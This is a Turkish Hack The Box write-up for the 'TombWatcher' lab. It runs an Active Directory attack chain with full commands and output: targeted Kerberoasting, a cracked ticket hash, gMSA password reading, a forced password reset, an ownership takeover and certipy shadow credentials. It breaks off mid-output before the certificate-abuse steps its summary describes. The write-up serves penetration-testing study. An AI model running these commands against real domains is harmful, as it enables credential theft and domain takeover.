---
title: "Hack The Box — TombWatcher Writeup"
date: "2026-12-10"
tags: ["Active Directory", "WriteSPN", "Targeted Kerberoasting", "gMSA", "ForceChangePassword", "WriteOwner", "GenericAll", "AD Recycle Bin Abuse", "ADCS", "ESC15", "ESC17", "LDAP Shell", "CRTP"]
excerpt: "Düşük yetkili bir kullanıcıdan başlayıp BloodHound ile çıkarılan altı adımlık bir ACL/DACL zincirini (WriteSPN → AddSelf → ReadGMSAPassword → ForceChangePassword → WriteOwner → GenericAll) takip ederek Domain Admin olunan; ardından AD Recycle Bin kötüye kullanımı ve AD CS ESC15/ESC17 zafiyeti üzerinden kalıcı bir Domain Admin hesabı oluşturulan tam Active Directory saldırı zinciri."
read: "18 dk"
---

> Bu rapor, angajman sırasında toplanan gerçek komut/çıktı loglarından derlenmiştir. Hiçbir hash, payload veya çıktı kısaltılmamıştır. Sadece yanlış yol denemeleri (örn. hatalı DNS çözümlemesi, yanlış sertifika EKU denemesi) kısaca not düşülmüş, asıl başarılı zincir tüm detaylarıyla korunmuştur.

---

## 1. Executive Summary

Bu değerlendirmede `tombwatcher.htb` Active Directory ortamına, gerçek hayattaki AD pentestlerinde olduğu gibi **düşük yetkili bir kullanıcı kimlik bilgisiyle** (`henry`) başlanmış ve **Domain Controller üzerinde Administrator yetkisi** elde edilerek test tamamlanmıştır.

BloodHound ile çıkarılan ACL (Access Control List) grafiği, `henry` kullanıcısından Domain Admin'e giden **altı adımlık bir yetki devri zinciri** ortaya koymuştur: Henry'nin `Alfred` üzerindeki **WriteSPN** yetkisi, Targeted Kerberoasting ile Alfred'in parolasının kırılmasını sağlamış; Alfred'in **AddSelf** yetkisiyle katıldığı `INFRASTRUCTURE` grubu, bir gMSA (`ansible_dev$`) hesabının yönetilen parolasını okuma hakkı (**ReadGMSAPassword**) taşımaktadır; bu gMSA hesabı ise `SAM` kullanıcısının parolasını zorla değiştirme (**ForceChangePassword**) yetkisine sahiptir. `SAM`, `JOHN` kullanıcısının sahipliğini değiştirip (**WriteOwner**) kendine **GenericAll** vererek `JOHN`'u ele geçirmiştir. Son olarak `JOHN`'un AD CS'e ait bir OU üzerindeki **GenericAll** yetkisi, **AD Recycle Bin**'den silinmiş bir `cert_admin` hesabının geri getirilmesi ve bu hesap üzerinden **ESC15/ESC17** sertifika şablonu zafiyetinin istismarıyla Administrator kimliğine bürünmeyi (certificate-based authentication) mümkün kılmıştır. Elde edilen Administrator LDAP erişimiyle domaine kalıcı bir Domain Admin hesabı eklenerek test sonlandırılmıştır.

**Kritiklik:** Kritik — zincir, hiçbir bellek bozulması tabanlı exploit kullanılmadan; yalnızca **yanlış yapılandırılmış ACL/DACL hakları zinciri ve AD CS sertifika şablonu yanlış yapılandırması** üzerinden Domain Admin'e ulaşıyor.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `DC01.tombwatcher.htb` |
| IP | `10.129.232.167` |
| Domain | `tombwatcher.htb` |
| İşletim Sistemi | Windows Server 2019 (Build 17763) |
| Rolü | Domain Controller + AD CS (Certificate Authority) |
| Başlangıç Erişimi | `henry` / `H3nry_987TGV!` (düşük yetkili domain kullanıcısı) |

---

## 3. Attack Narrative (Saldırı Zinciri Özeti)

```text
HENRY (başlangıç kimlik bilgisi)
   │ WriteSPN
   ▼
ALFRED  ──(Targeted Kerberoasting → hashcat → "basketball")──┐
   │ AddSelf                                                  │
   ▼                                                          │
INFRASTRUCTURE (grup)                                         │
   │ ReadGMSAPassword                                         │
   ▼                                                          │
ANSIBLE_DEV$ (gMSA)                                            │
   │ ForceChangePassword                                      │
   ▼                                                          │
SAM  ──(parola reset: NewSamPassword123!)──┐                  │
   │ WriteOwner + GenericAll                │                  │
   ▼                                        │                  │
JOHN  ──(certipy shadow auto → NT hash)─────┘                  │
   │ GenericAll (ADCS OU)                                      │
   ▼                                                           │
AD Recycle Bin abuse → cert_admin geri getirildi                │
   │ parola reset (123456)                                     │
   ▼                                                           │
ESC15 / ESC17 (WebServer template, Enrollee Supplies Subject)   │
   │ certipy-ad req → administrator.pfx                        │
   ▼                                                           │
Administrator (certipy-ad auth -ldap-shell)                    │
   │ add_user + add_user_to_group "Domain Admins"               │
   ▼                                                           │
t13nn3s (kalıcı Domain Admin) → ROOT FLAG
```

---

## 4. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 4.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.232.167 -oN nmap.txt
```

```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-10 14:10 -0500
Nmap scan report for 10.129.232.167
Host is up (0.21s latency).
Not shown: 65515 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-10 15:11:46Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: tombwatcher.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.tombwatcher.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.tombwatcher.htb
| Not valid before: 2024-11-16T00:47:59
|_Not valid after:  2025-11-16T00:47:59
|_ssl-date: 2026-12-10T15:13:17+00:00; -4h00m00s from scanner time.
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: tombwatcher.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-10T15:13:18+00:00; -4h00m00s from scanner time.
| ssl-cert: Subject: commonName=DC01.tombwatcher.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.tombwatcher.htb
| Not valid before: 2024-11-16T00:47:59
|_Not valid after:  2025-11-16T00:47:59
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: tombwatcher.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.tombwatcher.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.tombwatcher.htb
| Not valid before: 2024-11-16T00:47:59
|_Not valid after:  2025-11-16T00:57:48
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: tombwatcher.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.tombwatcher.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.tombwatcher.htb
| Not valid before: 2024-11-16T00:47:59
|_Not valid after:  2025-11-16T00:47:59
|_ssl-date: 2026-12-10T15:13:18+00:00; -4h00m00s from scanner time.
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        .NET Message Framing
49666/tcp open  msrpc         Microsoft Windows RPC
49695/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49696/tcp open  msrpc         Microsoft Windows RPC
49698/tcp open  msrpc         Microsoft Windows RPC
49716/tcp open  msrpc         Microsoft Windows RPC
60710/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Port taramasında 88 (Kerberos), 389/636/3268/3269 (LDAP/LDAPS/Global Catalog), 445 (SMB), 5985 (WinRM) açık — klasik bir Domain Controller imzası. SSL sertifikasındaki `1.3.6.1.4.1.311.25.1` OID'i (NTDS CA Security Extension), ortamda **AD CS (Certificate Services)** kurulu olduğuna işaret ediyor; bu detay ileride kritik önem kazanacak.

**Hostname çözümlemesi için `/etc/hosts` güncellemesi** (AD/Kerberos işlemlerinin FQDN gerektirmesi nedeniyle zorunlu):

```bash
nxc smb 10.129.232.167 --generate-hosts file
```
```text
SMB         10.129.232.167  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
```

```bash
echo "10.129.232.167 DC01 DC01.tombwatcher.htb tombwatcher.htb" >> /etc/hosts
```

**Verilen kimlik bilgisinin hangi servislerde geçerli olduğunun doğrulanması:**

```bash
nxc smb 10.129.232.167 -u 'henry' -p 'H3nry_987TGV!'
```
```text
SMB         10.129.232.167  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.167  445    DC01             [+] tombwatcher.htb\henry:H3nry_987TGV! 
```

```bash
nxc ldap 10.129.232.167 -u 'henry' -p 'H3nry_987TGV!'
```
```text
LDAP        10.129.232.167  389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:tombwatcher.htb) (signing:None) (channel binding:Never) 
LDAP        10.129.232.167  389    DC01             [+] tombwatcher.htb\henry:H3nry_987TGV! 
```

```bash
nxc winrm 10.129.232.167 -u 'henry' -p 'H3nry_987TGV!'
```
```text
WINRM       10.129.232.167  5985   DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:tombwatcher.htb) 
WINRM       10.129.232.167  5985   DC01             [-] tombwatcher.htb\henry:H3nry_987TGV!
```

**Yorum:** `henry`, SMB ve LDAP'ta kimlik doğrulayabiliyor ancak WinRM'de `[-]` — yani bu hesapla doğrudan shell alınamıyor. Bu da yetki yükseltme zincirini LDAP/ACL seviyesinde kurmamız gerektiğini gösteriyor.

**Web servisi (port 80) incelemesi:**

```bash
feroxbuster -u http://10.129.232.167/
```
```text
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.13.1
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://10.129.232.167/
 🚩  In-Scope Url          │ 10.129.232.167
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.13.1
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
404      GET       29l       95w     1245c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
301      GET        2l       10w      159c http://10.129.232.167/aspnet_client => http://10.129.232.167/aspnet_client/
200      GET      334l     2089w   180418c http://10.129.232.167/iisstart.png
200      GET       32l       55w      703c http://10.129.232.167/
[####################] - 5m    270027/270027  0s      found:46      errors:1177   
```

**Yorum:** Default IIS sayfası dışında bir şey yok, web tarafı bu kutuda bir saldırı vektörü oluşturmuyor. Direkt AD enumeration'a odaklanıyoruz.

**SMB paylaşımları ve kullanıcı listesi:**

```bash
nxc smb 10.129.232.167 -u 'henry' -p 'H3nry_987TGV!' --shares
```
```text
SMB         10.129.232.167  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.167  445    DC01             [+] tombwatcher.htb\henry:H3nry_987TGV! 
SMB         10.129.232.167  445    DC01             [*] Enumerated shares
SMB         10.129.232.167  445    DC01             Share           Permissions     Remark
SMB         10.129.232.167  445    DC01             -----           -----------     ------
SMB         10.129.232.167  445    DC01             ADMIN$                          Remote Admin
SMB         10.129.232.167  445    DC01             C$                              Default share
SMB         10.129.232.167  445    DC01             IPC$            READ            Remote IPC
SMB         10.129.232.167  445    DC01             NETLOGON        READ            Logon server share 
SMB         10.129.232.167  445    DC01             SYSVOL          READ            Logon server share 
```

```bash
nxc smb 10.129.232.167 -u 'henry' -p 'H3nry_987TGV!' --users
```
```text
SMB         10.129.232.167  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.167  445    DC01             [+] tombwatcher.htb\henry:H3nry_987TGV! 
SMB         10.129.232.167  445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                               
SMB         10.129.232.167  445    DC01             Administrator                 2025-04-25 14:56:03 0       Built-in account for administering the computer/domain 
SMB         10.129.232.167  445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain 
SMB         10.129.232.167  445    DC01             krbtgt                        2024-11-16 00:02:28 0       Key Distribution Center Service Account 
SMB         10.129.232.167  445    DC01             Henry                         2025-05-12 15:17:03 0        
SMB         10.129.232.167  445    DC01             Alfred                        2025-05-12 15:17:03 0        
SMB         10.129.232.167  445    DC01             sam                           2025-05-12 15:17:03 0        
SMB         10.129.232.167  445    DC01             john                          2025-05-19 13:25:10 0        
SMB         10.129.232.167  445    DC01             [*] Enumerated 7 local users: TOMBWATCHER
```

Standart share'ler dışında özel bir paylaşım yok, ancak kullanıcı listesinde `Alfred`, `sam`, `john` — zincirde sırayla ele geçireceğimiz hesaplar görünüyor.

---

### 4.2 Bulgu #1 — BloodHound ile ACL/DACL Saldırı Yolu Analizi

Manuel ACL okumak yerine BloodHound ile LDAP üzerinden tüm ortamı topluyoruz:

```bash
bloodhound-python -ns 10.129.232.167 -u 'henry' -p 'H3nry_987TGV!' -d tombwatcher.htb --zip -c all
```
```text
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: tombwatcher.htb
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
INFO: Connecting to LDAP server: dc01.tombwatcher.htb
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Found 9 users
INFO: Found 53 groups
INFO: Found 2 gpos
INFO: Found 2 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC01.tombwatcher.htb
INFO: Done in 00M 38S
INFO: Compressing output into 20261210142742_bloodhound.zip
```

**Not:** Kerberos TGT alırken saat kayması (clock skew) hatası alındı; araç otomatik olarak NTLM'e düşüp toplamaya devam etti. İleride Kerberos gerektiren işlemlerde (ör. gMSA TGT alımı, `certipy` ile kimlik doğrulama) saat senkronizasyonu tekrar sorun çıkarabilir, bu yüzden takip edilmesi gerekiyor.

Çıkan zip'i BloodHound'a import edip `henry` → Domain Admins için Shortest Path sorgusu çalıştırdığımızda şu ACL zincirini buluyoruz:

1. **HENRY → (WriteSPN) → ALFRED** — Henry'nin, Alfred üzerinde SPN yazma yetkisi var.
2. **ALFRED → (AddSelf) → INFRASTRUCTURE** — Alfred, `INFRASTRUCTURE` grubuna kendini ekleyebiliyor.
3. **INFRASTRUCTURE → (ReadGMSAPassword) → ANSIBLE_DEV$** — Grup, `ansible_dev$` gMSA hesabının yönetilen parolasını okuyabiliyor.
4. **ANSIBLE_DEV$ → (ForceChangePassword) → SAM** — gMSA makine hesabı, `SAM`'in parolasını zorla değiştirebiliyor.
5. **SAM → (WriteOwner) → JOHN** — `SAM`, `JOHN`'un sahipliğini değiştirebiliyor.
6. **JOHN → (GenericAll) → ADCS OU** — `JOHN`, AD CS ile ilgili bir OU üzerinde tam yetkiye sahip.

Bu zincir tüm exploitation planımızı belirliyor.

---

### 4.3 Bulgu #2 — Henry → Alfred: WriteSPN ile Targeted Kerberoasting

Henry'nin Alfred üzerinde `WriteSPN` yetkisi var. Normalde Kerberoasting yalnızca zaten SPN'i olan service account'larda işe yarar; ama `WriteSPN` hakkıyla SPN'i olmayan bir kullanıcıya sahte bir SPN yazıp onu da kerberoastable hale getirebiliriz — buna **Targeted Kerberoasting** deniyor.

**Alfred'e sahte SPN yazılması:**

```bash
bloodyad --host 10.129.232.167 -d tombwatcher.htb -u 'Henry' -p 'H3nry_987TGV!' set object 'Alfred' servicePrincipalname -v 'ops/fake'
```
```text
[+] Alfred's servicePrincipalName has been updated
```

**Alfred için TGS isteyip hash'in kerberoasting ile çekilmesi:**

```bash
nxc ldap 10.129.232.167 -u 'Henry' -p 'H3nry_987TGV!' --kerberoasting alfred_hash.txt
```
```text
LDAP        10.129.232.167  389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:tombwatcher.htb) (signing:None) (channel binding:Never) 
LDAP        10.129.232.167  389    DC01             [+] tombwatcher.htb\Henry:H3nry_987TGV! 
LDAP        10.129.232.167  389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.129.232.167  389    DC01             [*] Total of records returned 1
LDAP        10.129.232.167  389    DC01             [*] sAMAccountName: Alfred, memberOf: [], pwdLastSet: 2025-05-12 11:17:03.526670, lastLogon: <never>
LDAP        10.129.232.167  389    DC01             $krb5tgs$23$*Alfred$TOMBWATCHER.HTB$tombwatcher.htb\Alfred*$f25af488dc2ed8e013e684e7936633db$56daa0acf08679773bcd2531fd8d6df59229712a942f7b13856470640996bae63f4e4197fab2b50fb6b1cfa0839805c7c2336f7220e3d926fc36e6b2298aa1c0e6f514c257352a925611f93466d921dc4303e2bd35c692aa1f4214f05686100bb69210db77c515afddaf70b1b9d47da12fd794f2fb590b40188dffec0b44f73ccb73d80eddaebb20c8352ba76dae5a6c34b82671dbbe2ced456c07a44b58aeaaa7306acb6ce9969cefdfb7128bad2932b1ffeb00bb3f4fa688bcede86bb47c93877a40443343846c346344cd28e7f73135e482dfb274a639ca4130dad3e48adc437799990d026ca86e1ebe70f53b0e80c6caf549dfe837c75317dd511749fdf32ac8a4b76bd0a11a21ccfb25ad5440bd055461aa8a5e971883251b982425a38c6ecd615ab31067f97064f64c703fc1d603dde14331d1919a0fa9db15b9a0196e2ab00a01d037b5c70bad63b9eb6fdc9663f818b7526f9a086b27abeb0283dc4678b335c83c24698aaf1dd21909a647367203bb08bf737fc714f38f10addb00e7449a05957eab263eaf9bbe50c25931c5e933ba2e8e2598608f638783f23c6b68d2db7c46536a6e48110d8a09333227b4539a16f451321c79edfe51a507611029d2e636e6f4bcc549317eaed028c0a628cdf73bd1816b00a4621837f1d91de76a7345c189851c7b749276c9b8a1d5a0e9c836bed2c0ce7c9a7d6d3d1010d3d3884038419d25fbf88afa2e266ea0a55eb93d2be3c6b9888c2940d8633cc7cc559bd65a8bc4d1fa66646021a28d86f10b089a9eadf05ccf5ebc27d1a42b637526b4f022b6620bae012ce68e6278d68bb30d6daaf4b18963dcde7f80fbb809cefcf75b0f6cbb071ba34e2115c22e284b623993fcf7478e49468e4118161fb8ef558df7c461f7a8c86b1da1f8a50936e1855b46d2809a0df76e6d9d4eaff4b184a4ba3cde192c56a63465027c62c237ad80d9b4e38adc4ebdb2401dc0f52a0984547ca4332964f4192a213a4f48d59fb023bc6e66e759b09fa5d51dd60a3ce7074f1ed87a4d1c1e9a8cf963abe003415ba5e70cb13edfa7be62d8d503b5a0c0446b22dae8473c89844c7de1f4f8769aa96b51e7e6e922125dd909dbe03f811390316bc049862f6b271da4a5b7afea1a40dda9b60545913d37adddb88f3321557a16b92262eb38cb6e2d64c09976a4b1ebbd3a0f41d7c515bc28723a3ce22451de09366740593d6a04709aef54aa888a9dcb2099e07b6534b09e30ccef49a3a32b7a126671314969e7c3855df311cda6815d286f38e9701e784aba81e6958828f50e1838be5b63587e0f05c41cb2b387733637bdb3c5cb80b0e47702eaae51e98822a850abec166fe71787662f7561189b85695522de2f9ac636943b6873151d00bbed0d735cdde4fc777d0ae8b33e564b38efd77010aee001d3595c262f1e22d9481b7dca7ac5f8df21d0d1cfdeb46bb8dc9ee4d235a57e
```

**Çıkan hash'in hashcat ile kırılması (mode 13100 — Kerberos 5, TGS-REP etype 23):**

```bash
hashcat -m 13100 alfred_hash.txt /usr/share/wordlists/rockyou.txt
```
```text
hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-12th Gen Intel(R) Core(TM) i5-12400F, 1872/3745 MB (1872 MB allocatable), 4MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 513 MB (1196 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

$krb5tgs$23$*Alfred$TOMBWATCHER.HTB$tombwatcher.htb\Alfred*$f25af488dc2ed8e013e684e7936633db$56daa0acf08679773bcd2531fd8d6df59229712a942f7b13856470640996bae63f4e4197fab2b50fb6b1cfa0839805c7c2336f7220e3d926fc36e6b2298aa1c0e6f514c257352a925611f93466d921dc4303e2bd35c692aa1f4214f05686100bb69210db77c515afddaf70b1b9d47da12fd794f2fb590b40188dffec0b44f73ccb73d80eddaebb20c8352ba76dae5a6c34b82671dbbe2ced456c07a44b58aeaaa7306acb6ce9969cefdfb7128bad2932b1ffeb00bb3f4fa688bcede86bb47c93877a40443343846c346344cd28e7f73135e482dfb274a639ca4130dad3e48adc437799990d026ca86e1ebe70f53b0e80c6caf549dfe837c75317dd511749fdf32ac8a4b76bd0a11a21ccfb25ad5440bd055461aa8a5e971883251b982425a38c6ecd615ab31067f97064f64c703fc1d603dde14331d1919a0fa9db15b9a0196e2ab00a01d037b5c70bad63b9eb6fdc9663f818b7526f9a086b27abeb0283dc4678b335c83c24698aaf1dd21909a647367203bb08bf737fc714f38f10addb00e7449a05957eab263eaf9bbe50c25931c5e933ba2e8e2598608f638783f23c6b68d2db7c46536a6e48110d8a09333227b4539a16f451321c79edfe51a507611029d2e636e6f4bcc549317eaed028c0a628cdf73bd1816b00a4621837f1d91de76a7345c189851c7b749276c9b8a1d5a0e9c836bed2c0ce7c9a7d6d3d1010d3d3884038419d25fbf88afa2e266ea0a55eb93d2be3c6b9888c2940d8633cc7cc559bd65a8bc4d1fa66646021a28d86f10b089a9eadf05ccf5ebc27d1a42b637526b4f022b6620bae012ce68e6278d68bb30d6daaf4b18963dcde7f80fbb809cefcf75b0f6cbb071ba34e2115c22e284b623993fcf7478e49468e4118161fb8ef558df7c461f7a8c86b1da1f8a50936e1855b46d2809a0df76e6d9d4eaff4b184a4ba3cde192c56a63465027c62c237ad80d9b4e38adc4ebdb2401dc0f52a0984547ca4332964f4192a213a4f48d59fb023bc6e66e759b09fa5d51dd60a3ce7074f1ed87a4d1c1e9a8cf963abe003415ba5e70cb13edfa7be62d8d503b5a0c0446b22dae8473c89844c7de1f4f8769aa96b51e7e6e922125dd909dbe03f811390316bc049862f6b271da4a5b7afea1a40dda9b60545913d37adddb88f3321557a16b92262eb38cb6e2d64c09976a4b1ebbd3a0f41d7c515bc28723a3ce22451de09366740593d6a04709aef54aa888a9dcb2099e07b6534b09e30ccef49a3a32b7a126671314969e7c3855df311cda6815d286f38e9701e784aba81e6958828f50e1838be5b63587e0f05c41cb2b387733637bdb3c5cb80b0e47702eaae51e98822a850abec166fe71787662f7561189b85695522de2f9ac636943b6873151d00bbed0d735cdde4fc777d0ae8b33e564b38efd77010aee001d3595c262f1e22d9481b7dca7ac5f8df21d0d1cfdeb46bb8dc9ee4d235a57e:basketball

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*Alfred$TOMBWATCHER.HTB$tombwatcher.htb...35a57e
Time.Started.....: Thu Dec 10 10:38:31 2026 (0 secs)
Time.Estimated...: Thu Dec 10 10:38:31 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:   422.7 kH/s (3.93ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 4096/14344385 (0.03%)
Rejected.........: 0/4096 (0.00%)
Restore.Point....: 0/14344385 (0.00%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: 123456 -> oooooo
Hardware.Mon.#01.: Util: 30%
```

**Kırılan kimlik bilgisi:** `Alfred : basketball`

---

### 4.4 Bulgu #3 — Alfred → INFRASTRUCTURE Grubu (AddSelf) → gMSA Parolasının Okunması (ReadGMSAPassword)

Alfred'in `INFRASTRUCTURE` grubuna kendini ekleyebilme (`AddSelf`) yetkisi var; bu grup ise `ansible_dev$` gMSA hesabının yönetilen parolasını okuma hakkına sahip.

**Alfred'in INFRASTRUCTURE grubuna eklenmesi:**

```bash
bloodyad --host 10.129.232.167 -d tombwatcher.htb -u 'Alfred' -p 'basketball' add groupMember 'INFRASTRUCTURE' 'Alfred'
```
```text
[+] Alfred added to INFRASTRUCTURE
```

**gMSA'nın yönetilen parolasının (msDS-ManagedPassword) okunması:**

```bash
bloodyad --host 10.129.232.167 -d tombwatcher.htb -u 'Alfred' -p 'basketball' get object 'ANSIBLE_DEV$' --attr msDS-ManagedPassword
```
```text
distinguishedName: CN=ansible_dev,CN=Managed Service Accounts,DC=tombwatcher,DC=htb
msDS-ManagedPassword.NT: 46b5ec453966c07abaf79136529ce69c
msDS-ManagedPassword.B64ENCODED: pf6h1g4jgn8cITsPol/WA0nNOspsZMrMmUds9C8iGN25919YW/xYAq/bmybrRQGwM3VvqckDgBqB8oBtZ+1j8DU2WrJeTkUDxP5q1PXjFpKglg7eAxmHyzjHqwErWc1ptz8MKgwu3MPJD73X/MWL/ljqWnCTZdUMxPxrsSxcBimkwyU5OrcHtD0HmS3JcDutbVLuYxLTfNKMuDYifIy9JojM39IpnuNJar6xdyP85Ck6BTfA1lPl9PtygIO+e3xgrCeleuu/bDqTPEgpxNA7PJa41FOiwI/giph8ALvIlf7gVC+JddzEi1dfg35PFK2JLv/booi5EMxr4ZvTRqctXQ==
```

**Etki:** `ansible_dev$` gMSA hesabının NT hash'i elde edildi: **`46b5ec453966c07abaf79136529ce69c`**. gMSA hesapları normalde parolası AD tarafından otomatik rotasyonla yönetilen, kimsenin parolasını bilmediği service account'lardır; `ReadGMSAPassword` hakkı bu hash'i doğrudan AD'den okumamızı sağladı — kırmaya gerek yok.

---

### 4.5 Bulgu #4 — ANSIBLE_DEV$ → SAM (ForceChangePassword)

gMSA hesabının `SAM` kullanıcısı üzerinde `ForceChangePassword` yetkisi var. Bu yetki, mevcut parolayı bilmeden doğrudan yeni bir parola set etmemizi sağlıyor.

```bash
bloodyad --host 10.129.232.167 -d tombwatcher.htb -u 'ANSIBLE_DEV$' -p ':46b5ec453966c07abaf79136529ce69c' set password 'SAM' 'NewSamPassword123!'
```
```text
[+] Password changed successfully!
```

```bash
nxc smb 10.129.232.167 -u 'SAM' -p 'NewSamPassword123!'
```
```text
SMB         10.129.232.167  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:tombwatcher.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.167  445    DC01             [+] tombwatcher.htb\SAM:NewSamPassword123! 
```

**Etki:** `SAM` kullanıcısının kontrolü ele geçirildi.

---

### 4.6 Bulgu #5 — SAM → JOHN (WriteOwner + GenericAll) → NT Hash (Shadow Credentials)

`SAM`'in `JOHN` kullanıcısı üzerinde `WriteOwner` yetkisi var. Önce `JOHN`'un sahipliğini kendimize (`SAM`) alıyoruz, ardından sahip olduğumuz için kendimize `GenericAll` yetkisi veriyoruz. `GenericAll` ile artık `JOHN` üzerinde **Shadow Credentials** saldırısı (msDS-KeyCredentialLink üzerinden sahte sertifika ekleyip NT hash çekme) uygulanabilir.

```bash
bloodyad --host 10.129.232.167 -d tombwatcher.htb -u 'SAM' -p 'NewSamPassword123!' set owner 'JOHN' 'SAM'
```
```text
[+] Old owner S-1-5-21-1392491010-1358638721-2126982587-512 is now replaced by SAM on JOHN
```

```bash
bloodyad --host 10.129.232.167 -d tombwatcher.htb -u 'SAM' -p 'NewSamPassword123!' add genericAll 'JOHN' 'SAM'
```
```text
[+] SAM has now GenericAll on JOHN
```

**`certipy-ad shadow auto` ile Shadow Credentials saldırısı — JOHN'un NT hash'inin çekilmesi:**

```bash
certipy-ad shadow auto -target 10.129.232.167 -u 'SAM' -p 'NewSamPassword123!' -account 'JOHN'
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting user 'john'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '936d50e7126f4177b1e4d4cb73adca0c'
[*] Adding Key Credential with device ID '936d50e7126f4177b1e4d4cb73adca0c' to the Key Credentials for 'john'
[*] Successfully added Key Credential with device ID '936d50e7126f4177b1e4d4cb73adca0c' to the Key Credentials for 'john'
[*] Authenticating as 'john' with the certificate
